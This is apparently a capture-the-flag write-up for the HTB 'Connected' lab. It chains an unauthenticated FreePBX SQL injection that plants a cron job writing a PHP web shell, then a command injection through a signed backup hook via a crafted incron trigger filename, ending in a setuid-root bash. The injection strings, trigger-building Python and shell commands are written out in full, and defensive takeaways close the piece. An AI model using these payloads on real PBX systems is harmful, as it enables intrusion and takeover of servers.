# Connected: Technical Writeup (Public Copy)

**Target:** HTB Connected, Linux (CentOS 7, Apache 2.4.6, PHP 7.4.16, FreePBX 16.0.40.7, Asterisk) · **Authorized lab exercise only**
**Chain:** an unauthenticated SQL injection in FreePBX that becomes a scheduled job, the job writing a web shell as the telephony account, and a root-owned incron helper that validates a signed hook but passes an attacker-controlled field into the shell command that hook builds.

> Public writeups supplied the route. Every step below was re-executed against the assigned lab host. Credentials and flags are redacted.

## 1. Reconnaissance

Only three ports answer: 22, 80 and 443. Everything else the first scan asks about is filtered, including the usual mail and database ports. The scans themselves are unreliable in the same way they were on other boxes in this range: a full connect scan over the VPN ran past ten minutes without producing output, while a targeted list returned in seconds. Re-scan rather than trusting the first contradiction.

Port 80 answers with a 301 to `connected.htb`, and the banner is old enough to be a fingerprint on its own: Apache 2.4.6 with PHP 7.4.16 on CentOS.

The TLS certificate on 443 is self-signed with `CN=pbxconnect`, which names the appliance before any page loads. Following the redirect lands on `/admin/config.php` with a title of **FreePBX Administration** and a footer of **FreePBX 16.0.40.7**. A PBX means Asterisk, a web administration application, and a scheduler, and all three are worth reading carefully.

## 2. Reaching the vhost without root

The application only answers by name. Editing `/etc/hosts` needs local root, which this environment does not have, so the name has to be resolved inside the client instead. For `curl` the flag is `--resolve`. For a Python exploit, replacing `socket.getaddrinfo` for one hostname is enough:

```python
_original = socket.getaddrinfo

def getaddrinfo(host, *args, **kwargs):
    if host == "connected.htb":
        host = TARGET_IP
    return _original(host, *args, **kwargs)

socket.getaddrinfo = getaddrinfo
```

The URL still carries `connected.htb`, so the `Host` header and the TLS server name are correct, and only the address lookup is redirected. This is a small thing that decides whether a public PoC runs at all.

## 3. CVE-2025-57819: injection without a session

The endpoint module's `model` action takes parameters from the request and passes them into a query without authenticating the caller. The published artifact generator sends a stacked statement through the `brand` parameter:

```
?module=FreePBX\modules\endpoint\ajax&command=model&template=x&model=model&brand=x';
   INSERT INTO cron_jobs (modulename, jobname, command, class, schedule, max_runtime, enabled, execution_order)
   VALUES ('sysadmin','<job>','echo "<base64 php>"|base64 -d >/var/www/html/<file>.php',NULL,'* * * * *',30,1,1) -- 
```

Two properties make it work. The endpoint module is reachable without a session, and the application stores its own scheduled jobs in a table it later executes. A row inserted there is not data to FreePBX, it is code: within one minute the scheduler runs the command as the account that owns the application and writes a PHP file into the document root.

The response to the injection is unremarkable, and the exploit has to poll for the dropped file. In practice the shell appeared inside the first minute:

```bash
curl -sk "https://connected.htb/<file>.php?cmd=id"
# uid=999(asterisk) gid=1000(asterisk)
```

The user flag sits in `/home/asterisk/user.txt` and is readable because the file is owned by root with group `asterisk`.

## 4. Reading the automation before using it

The obvious root target on a PBX is the automation that runs as root, and the incron tables are where it lives. Three files in `/etc/incron.d`:

| Table | Rule | Runs as |
|---|---|---|
| `sysadmin` | `/var/spool/asterisk/incron` on modify, attrib, close-write, executing `/usr/bin/sysadmin_manager $#` | root |
| `local` | `/usr/local/asterisk/incron`, same helper with `--local` | root |
| `legacy` | a list of one-shot triggers in `/var/spool/asterisk/sysadmin`, each calling a `/usr/sbin/sysadmin_*` script | root |

The helper is unencoded PHP with a comment inviting security review, which makes it readable rather than guessable. It performs a deliberate sequence of checks:

1. hash of the shared includes file, to detect tampering of the helper's own library
2. the trigger name matches `module_hook` or `module.hook.params`
3. `module.sig` exists for the module
4. GPG verification of that signature, and the signing key against a whitelist of Sangoma keys
5. the requested hook is listed in the signature's hash table, and its SHA-256 still matches
6. the parameters contain only printable characters and none of `` ` ' " $ > < & ; ``

If every check passes it runs `system("$hookfile $params")` as root.

Checks 1 to 5 are about the integrity of the code. Check 6 is about the data, and it looks only at the string that arrives, not at anything that string is later decoded into. That gap is the whole escalation.

## 5. Two paths, one of which is a dead end on this instance

The published routes split here.

**The legacy restart script.** One legacy rule maps `/var/spool/asterisk/sysadmin/dahdi_restart` to `/usr/sbin/sysadmin_dahdi_restart`, which stops Asterisk, restarts the DAHDI service and starts Asterisk again. The DAHDI init script sources `/etc/dahdi/init.conf`, and that file is owned by `asterisk` and writable by it. Appending a line to it and triggering the rule is the shorter path.

On this instance that rule never fired. Repeated triggers across windows long enough to cover both sleeps in the script left the Asterisk PID unchanged, and a second legacy rule chosen for its visible side effect changed nothing either. Trigger files written to the other two directories were consumed immediately and the helper deleted them, so incrond was healthy: only the `legacy` table was inert. That is worth stating plainly, because a writeup that assumes all three tables are active sends the next reader down a hole.

**The signed hook.** The backup module ships a hook that is already signed and already runs as root:

```php
$settings = @json_decode(gzuncompress(@base64_decode(str_replace('_', '/', $argv[1]))), true);
$warm = $settings[4];
$command = '/usr/sbin/fwconsole backup --backup=' . escapeshellarg($buid) . '' . $warm
         . ' --transaction=' . escapeshellarg($jobid) . ' >> ' . $location . '/backup_' . $jobid . '_out.log ...';
exec($command);
```

`sprintf`-style filtering never happens to `$warm`. The trigger name is base64, so it contains none of the six characters the helper blocks, and the hook file is untouched, so the signature and hash checks pass. The decoded field is concatenated into a shell command as root.

Two details cost real time and belong in any reproduction:

- **zlib, not gzip.** The hook calls `gzuncompress`, which is zlib format. A payload built with gzip compresses and decodes fine in Python and produces an empty field in PHP, and the helper then runs the hook with no injection at all, silently.
- **The root hook's writes to `/tmp` did not land.** The same payload executed correctly when the helper was invoked by hand as `asterisk`, which proved the payload was valid while the root path appeared to do nothing. Retargeting the payload to the document root and to `chmod 4755 /bin/bash`, instead of writing a copy under `/tmp`, produced root immediately. Whatever the cause, a marker written somewhere the analyst controls is what distinguishes a broken payload from a silent write failure.

The working trigger:

```python
settings = ["x", "1", "1", "/var/www/html", "; id > /var/www/html/who.txt; chmod 4755 /bin/bash; :"]
blob = base64.b64encode(zlib.compress(json.dumps(settings).encode())).decode().replace("/", "_")
# write base64(zlib(json)) into /var/spool/asterisk/incron/backup.perform-backup.<blob>
```

`/bin/bash -p` then reports `euid=0(root)` and the root flag is readable.

## 6. Defensive takeaways

- **Patch the appliance, and do not expose its administration interface.** The injection was unauthenticated, but even authenticated abuse would have been possible from a laptop if the UI were reachable.
- **Treat a job table as executable code.** Anything that cron will run, or that a scheduler stores and later executes, needs the same review as a source file. An INSERT should not be a code deployment.
- **Do not let the runtime account write into the document root.** One writable directory turned a database row into a persistent shell.
- **Signatures protect code, not data.** A signed hook is only as safe as the arguments it receives. Validate each parameter against an allowlist and never build a shell string from a decoded field.
- **The trigger directory is an API.** A root service that runs on filenames must own its spool directory and must not accept names from an unprivileged account.
- **A root process must not source a service-owned file.** Even where the rule is inactive, the permission on `/etc/dahdi/init.conf` is a latent root escalation.
- **Watch for the pattern, not the product.** A privileged runner that validates an artifact and then interpolates an identifier into a command is common to build systems, backup tools and PBX appliances alike.

## Evidence handling

Flags were stored only in the local workspace and submitted through the authorized lab interface. No credential or flag value appears in this document. The web shell, the setuid copy of bash, the triggered spool files and the appended configuration line were removed at the end of the exercise.